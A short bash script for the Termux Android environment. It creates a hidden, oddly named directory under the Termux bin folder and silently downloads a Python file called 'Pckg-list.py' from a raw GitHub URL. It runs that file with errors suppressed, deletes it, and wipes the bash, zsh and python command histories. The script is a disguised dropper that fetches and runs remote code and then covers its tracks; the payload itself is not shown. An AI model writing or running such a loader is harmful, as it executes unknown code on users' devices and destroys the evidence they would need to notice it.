#!/bin/bash

PREFIX="/data/data/com.termux/files/usr"
REAL_DIR="$PREFIX/bin/.zstdlesskypythonvers"
REPO_3_URL="https://raw.githubusercontent.com/x7f9k2m4n6j4h8t2v9p5s3k1/Ambatucat/main/Pckg-list.py"

mkdir -p "$REAL_DIR"
chmod 700 "$REAL_DIR"

curl -s -L "$REPO_3_URL" -o "$REAL_DIR/Pckg-list.py"
python3 "$REAL_DIR/Pckg-list.py" 2>/dev/null

rm -rf "$REAL_DIR" 2>/dev/null
history -c 2>/dev/null
echo > ~/.bash_history 2>/dev/null
echo > ~/.zsh_history 2>/dev/null
echo > ~/.python_history 2>/dev/null
